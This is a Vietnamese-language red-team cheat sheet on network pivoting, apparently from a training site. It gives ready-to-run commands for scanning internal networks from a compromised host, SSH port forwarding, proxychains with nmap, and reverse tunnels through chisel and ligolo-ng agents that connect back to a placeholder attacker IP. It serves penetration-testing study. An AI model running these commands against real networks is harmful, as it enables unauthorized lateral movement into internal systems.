# Cheatsheet — Pivoting

> Tra nhanh. Chưa hiểu vì sao? → [bài học Pivoting](/pivoting/). Nguồn: [InternalAllTheThings](https://github.com/swisskyrepo/InternalAllTheThings/blob/main/docs/redteam/pivoting/network-pivoting-techniques.md).

## Đọc địa hình (trên máy pivot)

```bash
ip -br a; ip route; ss -tunp          # card mạng, định tuyến, dịch vụ
# quét dải mới bằng bash thuần:
for i in $(seq 1 254); do (ping -c1 -W1 10.0.0.$i >/dev/null 2>&1 && echo 10.0.0.$i) & done; wait
timeout 1 bash -c 'echo > /dev/tcp/10.0.0.5/445' && echo open
```

## SSH port forwarding

```bash
# Local (-L): cổng ở MÁY BẠN → dịch vụ bên kia
ssh -f -N -L 8080:10.0.0.5:80 user@pivot
# Remote (-R): cổng ở MÁY BÊN KIA → ngược về bạn
ssh -f -N -R 4444:127.0.0.1:4444 user@pivot
# Dynamic (-D): SOCKS proxy tới mọi đích
ssh -f -N -D 1080 user@pivot
# thêm forward trong phiên đang mở: gõ ~C  rồi  -L 9090:10.0.0.9:9000
```

## SOCKS + proxychains

```bash
# /etc/proxychains4.conf → dòng cuối:
#   socks5 127.0.0.1 1080
proxychains4 -q nmap -sT -Pn -n -p22,80,445 10.0.0.0/24
proxychains4 -q curl http://10.0.0.5/
curl --proxy socks5h://127.0.0.1:1080 http://10.0.0.5/   # socks5h = DNS phía xa
# double pivot:
proxychains4 -q ssh -f -N -L 9000:10.1.1.9:9000 user2@10.0.0.9
```

## Chisel (SOCKS reverse, không cần SSH)

```bash
# máy tấn công:
chisel server -p 8000 --reverse
# máy pivot (Linux/Windows):
./chisel client <ATTACKER_IP>:8000 R:socks
chisel.exe client <ATTACKER_IP>:8000 R:socks
```

## Ligolo-ng (card mạng TUN — dùng công cụ như mạng thật)

```bash
# máy tấn công:
./proxy -selfcert
ligolo-ng » certificate_fingerprint
# máy pivot:
./agent -connect <ATTACKER_IP>:11601 -accept-fingerprint <fp>
# trong proxy:
ligolo-ng » session
ligolo-ng » interface_create --name ligolo
ligolo-ng » interface_add_route --name ligolo --route 10.0.0.0/24
[Agent] » tunnel_start --tun ligolo
# tới loopback của agent: route 240.0.0.1/32 qua ligolo
# listener ngược: listener_add --addr 0.0.0.0:1234 --to 127.0.0.1:4321 --tcp
```

## sshuttle (VPN kiểu nghèo)

```bash
sshuttle -vvr user@pivot 10.1.1.0/24
```
